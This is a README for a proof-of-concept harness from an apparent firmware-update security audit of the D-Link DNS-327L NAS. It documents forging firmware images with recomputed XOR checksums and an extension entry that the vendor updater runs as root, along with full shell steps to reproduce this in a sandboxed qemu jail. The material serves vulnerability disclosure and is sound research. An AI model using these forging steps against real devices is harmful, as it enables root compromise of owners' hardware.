# B14-08 — D-Link DNS-327L: PoC and emulation harness

Findings demonstrated here (see `../../README.md`):

1. the vendor updater accepts a firmware image whose rootfs was modified and whose four XOR words were
   recomputed (`forge.py flip|fix`),
2. an extension-table entry with `exec=1` is executed as root during the installation (`forge.py addext`).

## Files

| File | Purpose |
|---|---|
| `forge.py` | image tool: `show <img>`, `flip <in> <out> <offset>`, `fix <in> <out>`, `addext <in> <out> <dir> <name> <chmod> <exec> <payload>` (Python standard library only) |
| `poc.sh` | payload carried by the forged image (extension entry `/tmp/poc.sh`, `exec=1`) |
| `jail_build.sh` | assembles the qemu-arm root: initrd root (mtd2) as `/`, SquashFS (mtd3) as `/usr/local/modules`, `/bin/sh` and PATH shims |
| `xh.c` | static x86-64 launcher used as `#!` interpreter of the shims (this `qemu-arm` cannot execve a guest ELF: no binfmt_misc) |
| `run_case.sh` | runs the unmodified vendor `upload_firmware -D -n firmware` as uid 0 inside a bubblewrap jail |
| `logs/` | raw captured output of the runs quoted in the report |

## Reproduce (Tsinghua server, scratch dir is deleted afterwards)

```sh
set -e
R=~/FirmwareUpdateAudit/cve_reports/D-Link/DNS-327L__B14-08
export PATH=$HOME/.conda/envs/iotverify/bin:$PATH
W=$(mktemp -d)                       # scratch; mkdir parts
unzip -q ~/FirmwareUpdateAudit/downloads/batch_14/dlink/DNS-327L_FW_v1.10.zip -d "$W/zip"
FW="$W/zip/DLINK_DNS327L.1.10b02(3.13.0319.2018)"
# mtd3 = image.cfs: 2048-byte prefix, then SquashFS 4.0 (xz); mtd2 = uImage ramdisk (gzip -> ext2)
tail -c +$((0x48b9a8+1)) "$FW" | head -c $((0x267e800)) > "$W/image.cfs"
unsquashfs -processors 4 -no-progress -o 2048 -d "$W/sq" "$W/image.cfs"
tail -c +$((0x2a2380+64+1)) "$FW" | head -c $((0x1e9628-64)) | gunzip > "$W/ramdisk.ext2"
mkdir -p "$W/rd/root" && (cd "$W/rd" && debugfs -R 'rdump / root' "$W/ramdisk.ext2")
# forge the test images
P=~/.conda/envs/iotverify/bin/python
python3 -I "$R/poc/emu/forge.py" flip "$FW" "$W/stale.bin" 0x00500000
python3 -I "$R/poc/emu/forge.py" fix "$W/stale.bin" "$W/fixed.bin"
python3 -I "$R/poc/emu/forge.py" addext "$W/fixed.bin" "$W/ext.bin" /tmp poc.sh 755 1 "$R/poc/emu/poc.sh"
# build the jail and run the vendor updater on each image (one at a time; accepted cases end by timeout TMO)
gcc -static -O1 -o "$W/xh" "$R/poc/emu/xh.c"
bash "$R/poc/emu/jail_build.sh" "$W/rd/root" "$W/sq" "$W/xh" "$W/jail"
for c in stale fixed ext; do TMO=200 bash "$R/poc/emu/run_case.sh" "$W/jail" "$W/xh" "$W/$c.bin" "$W/out/$c"; done
cat "$W"/out/*/run.log; cat "$W/out/ext/ev/poc_proof.txt"
rm -rf "$W"
```

## What the run does and does not show

* `run_case.sh` starts the real `upload_firmware` (and through it the firmware's own `busybox`, `chmod`, `mv`,
  `flash_eraseall`, `nandwrite`, `nanddump`) under `qemu-arm -L /`; nothing in the jail can reach a disk or
  flash device (`--unshare-all`, no `/dev/mtd*`).
* For an accepted image the updater erases/writes NAND and then reads it back in a loop; without NAND that
  loop never ends, so the harness stops the run after `TMO` seconds (`bwrap exit: 124`). All decisive vendor
  lines (checksum comparison, `write … ok!`, extension handling, `flash_eraseall`/`nandwrite`) are printed
  before. The file staged for `/dev/mtd3` is copied to `out/<case>/ev/after/image.cfs`.
* `logs/`: `stale` (rejected: `Checksum error!`), `fixed3` (forged image accepted), `ext3` (forged image +
  payload executed as uid 0), `orig2` (official image, baseline), `static_forging_evidence.txt`,
  `emulation_staged_file_check.txt`, `test_images.txt` (SHA-256 of the three test images).
* `xh.c` logs every exec hand-off to `/ev/xh.log` and refuses to run `reboot`, `halt`, `poweroff`, `init`,
  `shutdown` and `mcu_upgrade`.
